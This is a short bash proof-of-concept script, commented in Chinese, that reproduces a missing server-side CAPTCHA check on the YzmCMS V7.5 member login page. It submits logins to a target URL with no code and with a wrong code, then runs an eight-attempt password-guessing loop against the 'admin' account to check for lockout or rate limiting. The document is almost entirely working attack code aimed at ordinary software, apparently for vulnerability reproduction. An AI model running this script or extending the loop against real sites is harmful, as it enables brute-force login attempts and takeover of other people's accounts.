#!/usr/bin/env bash
# YzmCMS V7.5 会员登录验证码服务端未校验 复现脚本
# 用法: ./yzmcms-member-login-captcha-bypass.sh http://TARGET
# 判据: 不带 code / 错 code 均返回 {"status":0,"message":"用户名或密码错误！"} ⇒ 校验被跳过
set -u
B="${1:?usage: $0 http://TARGET}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
LOGIN="$B/member/index/login.html"

echo "=== [1] 取会员登录页，确认前端声明验证码必填 ==="
curl -s -A "$UA" -c s1.txt "$LOGIN" -o mlogin.html
grep -oE '<input[^>]*name="code"[^>]*>' mlogin.html
grep -oE 'src="[^"]*api/index/code\.html[^"]*"' mlogin.html

echo "=== [2] 不带 code 提交 ==="
curl -s -A "$UA" -b s1.txt -X POST \
     --data 'username=admin&password=x' "$LOGIN"; echo

echo "=== [3] 强对照：带错误 code=ZZZZ ==="
curl -s -A "$UA" -c s2.txt "$LOGIN" -o /dev/null
curl -s -A "$UA" -b s2.txt -X POST \
     --data 'username=admin&password=wrongpw&code=ZZZZ&dosubmit=1' "$LOGIN"; echo

echo "=== [4] 同会话连发 8 次，看是否有锁定/429 ==="
for i in $(seq 1 8); do
  curl -s -o /dev/null -w "try $i -> %{http_code} %{time_total}s\n" -A "$UA" -b s1.txt \
       -X POST --data "username=admin&password=pw$i" "$LOGIN"
  sleep 0.3
done